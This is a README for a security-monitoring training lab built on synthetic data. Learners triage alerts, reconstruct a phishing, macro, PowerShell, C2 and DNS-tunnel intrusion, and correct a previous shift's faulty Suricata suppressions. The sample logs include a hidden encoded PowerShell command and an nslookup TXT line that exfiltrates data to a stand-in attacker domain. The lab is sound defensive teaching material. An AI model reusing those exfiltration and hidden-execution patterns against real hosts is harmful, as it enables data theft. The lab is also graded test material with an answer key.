# Lab 02-11 — SOC Shift Capstone: Multi-Stage Intrusion Among Approved and Noisy Activity

| Item | Value |
|---|---|
| Lab ID | `ccnacbr-lab-02-11-soc-shift-multi-stage-intrusion` |
| Track / Module | Security — CCNA Cybersecurity — [02 Security Monitoring](../../README.md) |
| Level | 3 Advanced |
| Difficulty | Advanced |
| Estimated time | 300 minutes |
| Platforms | VirtualBox, VMware Workstation, Hyper-V (one analyst VM) |
| Requirements | Ubuntu 24.04 + Suricata 7 + tshark + scapy, or Security Onion 2.4 evaluation — free |
| Exam mapping | CCNA Cybersecurity 200-201 v1.2 — 2.1, 2.2.a–g, 2.4.a–f, 2.5, 2.6, 2.7, 2.8, 2.9 |
| Validation status | Static review — `gen_shift.py`, `shift_triage.py` and both Suricata runs (7.0.3, `--runmode single`) were executed here on the synthetic data; output in section 10 is real |

> All data is synthetic: RFC 1918/5737 addresses, `.example` names, a harmless `Write-Output` command, placeholder "HR data".

## 1. Objective

- Work a realistic hour of SOC data end to end: alerts, full packet capture, session/flow data, transaction logs (email, proxy, NGFW) and endpoint telemetry.
- Separate **true positives**, **benign true positives** (approved activity that matches a rule) and noise, using the change calendar and asset inventory as context.
- Reconstruct one multi-stage intrusion across data sources (social engineering → endpoint execution → C2 → tunnelled exfiltration).
- Challenge a previous shift's conclusions and fix suppressions that hid the compromise.

**Success criteria (measurable):** six activities classified with verdict and evidence; the PC-HR03 chain reconstructed with
≥ 6 timestamped steps from ≥ 4 data sources; all six handover items corrected; `threshold.config` fixed so SIDs 9011004 and
9011005 fire again while the scanner stays suppressed; a priority order matching the answer key.

## 2. Scenario

You take over the afternoon shift at a retailer's SOC. The early shift left a handover (`data/previous-shift-handover.md`): a P1 "DDoS",
a "big exfiltration" from the backup server, and several items closed as benign. The SOC manager wants your own verdict on every item
within the hour, and a ranked list of what to contain first.

## 3. Required Devices

| Device | Role | Suggested image | Free option | Qty |
|---|---|---|---|---|
| SOC-WS | Analyst VM: Suricata, tshark, Python 3 + scapy (or Security Onion with the pcap imported) | Ubuntu 24.04 / Security Onion 2.4 | Yes | 1 |

## 4. Topology

The capture represents this (fictional) network; only SOC-WS is built.

```mermaid
flowchart LR
    ATK["198.51.100.44<br/>external attacker"] --> FW["NGFW + R1<br/>10.20.10.1 user GW"]
    C2["203.0.113.177<br/>telemetry-sync.example"] --- FW
    FW --- USERS["User VLAN 10.20.10.0/24<br/>PC-HR03 .83, rogue MAC ..01:99"]
    FW --- SRV["Servers 10.20.100.0/24<br/>SHOP-WEB01 .20, DNS01 .53, BKP01 .60"]
    FW --- MGMT["Tools 10.20.99.0/24<br/>LOADGEN01 .70, VSCAN01 .71"]
    FW -. mirror .-> SOC["SOC-WS / sensor"]
```

## 5. IP Addressing Table

| Asset | Address | Owner / criticality |
|---|---|---|
| SHOP-WEB01 | 10.20.100.20 | ecommerce / high |
| DNS01 | 10.20.100.53 | infra / high |
| BKP01 | 10.20.100.60 | infra / medium |
| PC-HR03 (user dana) | 10.20.10.83 | HR / high (HR data) |
| LOADGEN01 / VSCAN01 | 10.20.99.70 / .71 | web-team / secops, low |
| Gateway R1 | 10.20.10.1 (MAC 02:00:00:00:00:01) | infra / high |

## 6. VLAN Table

| VLAN | Subnet | Purpose |
|---|---|---|
| 10 | 10.20.10.0/24 | Users |
| 99 | 10.20.99.0/24 | Tools / management |
| 100 | 10.20.100.0/24 | Servers |

## 7. Configuration Files

| File | Purpose |
|---|---|
| [scripts/gen_shift.py](scripts/gen_shift.py) | Writes the shift data set (pcap + 7 log/context files) |
| [scripts/shift_triage.py](scripts/shift_triage.py) | `arp`, `beacon`, `timeline --host`, `context --eve` views |
| [rules/shift.rules](rules/shift.rules) | Six Suricata rules (SIDs 9011001–9011006) |
| [rules/threshold.config](rules/threshold.config) | Suppressions from the previous shift (planted faults) |
| [data/previous-shift-handover.md](data/previous-shift-handover.md) | The handover to verify |
| [answer-key/ANSWER-KEY.md](answer-key/ANSWER-KEY.md) | Instructor answer key |

## 8. Implementation Steps

**Task 1 — Load the shift.** `python3 scripts/gen_shift.py shift`. Inventory the data types you received and map each to 2.2
(full packet capture, session/flow data, transaction data, statistical data, metadata, alert data) and to its best use (2.4).

**Task 2 — Alerts with the suppressions as handed over.**

```bash
mkdir -p so-old && suricata --runmode single -r shift/shift.pcap -S rules/shift.rules -l so-old -k none \
  --set vars.address-groups.HOME_NET="[10.20.0.0/16]" --set threshold-file=rules/threshold.config
cut -c29- so-old/fast.log | sort
```

Then run again **without** `--set threshold-file=...` into `so/`. Which alerts were hidden?

**Task 3 — Context.** `python3 scripts/shift_triage.py shift context --eve so/eve.json`. Each alert now carries asset criticality and any
covering change. Classify each: true positive, benign true positive, false positive.

**Task 4 — What signatures do not see.** `python3 scripts/shift_triage.py shift arp` and `... beacon`;
`tshark -r shift/shift.pcap -Y 'arp.duplicate-address-detected'`. Explain why no Suricata rule fired for the beacon or the ARP spoofing,
and which data type exposed each (2.4).

**Task 5 — Reconstruct the intrusion.** `python3 scripts/shift_triage.py shift timeline --host 10.20.10.83`. Decode the PowerShell
(`echo <b64> | base64 -d | iconv -f utf-16le`). Write the chain with times and sources; label each step with its 2.7/2.8/2.9 technique
(AI-assisted spear-phishing with valid SPF/DKIM/DMARC on a lookalike, macro, encoded command, C2, DNS tunnelling).

**Task 6 — Fix the suppressions.** Edit a copy of `rules/threshold.config`: keep the scanner suppression, remove the others, and if you
must reduce DNS noise, scope by the resolver only. Rerun Task 2 with your file: 9011004 and 9011005 must fire.

**Task 7 — Correct the handover.** For each of the six items write: verdict, evidence (file + line/time), and action.

**Task 8 — Prioritise and report.** Rank the incidents, list containment steps, and state one detection improvement per attack
(e.g. DAI on the user VLAN, beacon analytics, WAF in blocking mode with logging, change-window-aware tuning of 9011006).

## 9. Verification

| Check | Pass condition |
|---|---|
| Alerts | Old run: no 9011004/9011005. Full run: 9011001–9011006 present (9011003 twice) |
| Context | 9011006 tied to CHG-4471; SQLi alerts on a high-criticality asset with no change |
| Hidden attacks | ARP MAC change for 10.20.10.1; beacon to telemetry-sync.example with cv < 0.1 |
| Timeline | ≥ 6 steps from email, proxy, Sysmon, NGFW and flow data |
| Suppressions | Fixed file restores 9011004 and 9011005 |
| Handover | Six items corrected as in the answer key |

## 10. Expected Output

As run here (Suricata 7.0.3, `--runmode single`, no threshold file):

```text
$ cut -c29- so/fast.log | sed 's/\[Classification[^]]*\] //' | sort
[**] [1:9011001:1] LAB TCP SYN port sweep from external host [**] [Priority: 2] {TCP} 198.51.100.44:60000 -> 10.20.100.20:...
[**] [1:9011002:1] LAB SQL injection UNION SELECT in URI [**] [Priority: 1] {TCP} 198.51.100.44:51001 -> 10.20.100.20:80
[**] [1:9011003:1] LAB SQL injection tautology or time-based in URI [**] [Priority: 1] {TCP} 198.51.100.44:51000 -> 10.20.100.20:80
[**] [1:9011003:1] LAB SQL injection tautology or time-based in URI [**] [Priority: 1] {TCP} 198.51.100.44:51002 -> 10.20.100.20:80
[**] [1:9011004:1] LAB macro-enabled Office document download [**] [Priority: 1] {TCP} 10.20.10.83:52000 -> 203.0.113.176:80
[**] [1:9011005:1] LAB DNS long TXT query (possible tunnel) [**] [Priority: 1] {UDP} 10.20.10.83:33000 -> 10.20.100.53:53
[**] [1:9011006:1] LAB SYN flood toward shop [**] [Priority: 2] {TCP} 10.20.99.70:41132 -> 10.20.100.20:80
```

With the handed-over `threshold.config`, only 9011001, 9011002, 9011003 (×2) and 9011006 remain.

```text
$ python3 shift_triage.py shift context --eve so/eve.json
13:05:00 sid=9011001 198.51.100.44 -> 10.20.100.20 asset=SHOP-WEB01(high) change=-  LAB TCP SYN port sweep from external host
13:07:00 sid=9011003 198.51.100.44 -> 10.20.100.20 asset=SHOP-WEB01(high) change=-  LAB SQL injection tautology or time-based in URI
13:07:20 sid=9011002 198.51.100.44 -> 10.20.100.20 asset=SHOP-WEB01(high) change=-  LAB SQL injection UNION SELECT in URI
13:07:40 sid=9011003 198.51.100.44 -> 10.20.100.20 asset=SHOP-WEB01(high) change=-  LAB SQL injection tautology or time-based in URI
13:15:00 sid=9011004 10.20.10.83 -> 203.0.113.176 asset=PC-HR03(high (HR data)) change=-  LAB macro-enabled Office document download
13:40:00 sid=9011005 10.20.10.83 -> 10.20.100.53 asset=DNS01(high) change=-  LAB DNS long TXT query (possible tunnel)
13:50:00 sid=9011006 10.20.99.70 -> 10.20.100.20 asset=SHOP-WEB01(high) change=CHG-4471  LAB SYN flood toward shop

$ python3 shift_triage.py shift arp
10.20.10.1      02:00:00:00:00:01@13:24:59 -> 02:00:00:00:01:99@13:25:00  <-- MAC CHANGED (possible ARP spoofing)

$ python3 shift_triage.py shift beacon
10.20.10.83     -> 203.0.113.177   sni=telemetry-sync.example   n= 10 mean= 120.3s cv=0.018  <-- REGULAR (beacon-like)

$ python3 shift_triage.py shift timeline --host 10.20.10.83
2026-12-21T13:13:00Z email    mid=88120 from=<benefits@hr-benefits-portal.example> to=<dana@corp.example.com> subject="Your 2027 benefits ...
2026-12-21T13:15:00Z proxy    10.20.10.83 dana GET http://hr-benefits-portal.example/hr/benefits-2027.docm 200 48211 ... category=newly-reg...
2026-12-21T13:15:15Z sysmon1  WINWORD.EXE benefits-2027.docm
2026-12-21T13:15:31Z sysmon1  powershell -nop -w hidden -enc VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAn...
2026-12-21T13:16:00Z ngfw     CORP\dana -> 203.0.113.177:443 app=ssl risk=high allow
2026-12-21T13:16:00Z sysmon3  powershell.exe -> telemetry-sync.example:443
2026-12-21T13:39:50Z sysmon1  nslookup -type=TXT <chunk>.d.telemetry-sync.example 10.20.100.53
2026-12-21T13:40:00Z flow     10.20.10.83 -> 10.20.100.53:53/UDP pkts=48 bytes=6900
```

The `context` view labels the DNS alert with the destination asset (DNS01); the affected host is the source, PC-HR03.

## 11. Troubleshooting Scenarios

| # | Planted fault | Symptom | Diagnose | Fix |
|---|---|---|---|---|
| F1 | Suppression of 9011005 for 10.20.0.0/16 | DNS tunnel invisible | Compare runs with/without the threshold file | Remove; tune by resolver or allow-listed domains only |
| F2 | Global suppression of 9011004 | Macro download invisible | Same | Remove; route to a lower-severity queue instead |
| F3 | Load test treated as DDoS | P1 raised during CHG-4471 | Change calendar | Change-aware tuning; cancel P1 |
| F4 | Name-based trust in "telemetry" | Beacon closed as benign | Process (powershell.exe), rhythm, new domain | Escalate; block domain/IP |
| F5 | ARP change assumed HA | MITM ignored | Inventory, MAC OUI, DAI logs | Locate port, shut, enable DAI |
| F6 | Volume-based exfil assumption | Approved backup chased | Change, account, category | Close with reference; look at DNS volume per host instead |

Lab environment issues: if alert counts differ between runs, use `--runmode single` (multi-threaded runs can split threshold windows);
if `eve.json` timestamps carry a local offset, the `context` view converts them to UTC.

## 12. Final Solution

See [answer-key/ANSWER-KEY.md](answer-key/ANSWER-KEY.md). Corrected `threshold.config`:

```text
suppress gen_id 1, sig_id 9011001, track by_src, ip 10.20.99.71
```

## 13. Lessons Learned

- Alerts are hypotheses; context (assets, changes, identity) decides the verdict.
- The most damaging items here produced either no alert (beacon, ARP) or an alert that was suppressed.
- Volume is a poor exfiltration indicator; 6.9 KB of DNS mattered more than 2 GB of approved backup.
- A handover is evidence to verify, not a conclusion to inherit.

## 14. Cleanup and Reset

1. `rm -rf shift/ so/ so-old/ so-fixed/` on SOC-WS.
2. If imported into Security Onion: delete the imported pcap case (`so-import-pcap` imports are removable via the Grid/Cases UI) or revert the VM snapshot.
3. Keep `rules/threshold.config` as shipped for the next learner: `git checkout -- rules/threshold.config`.
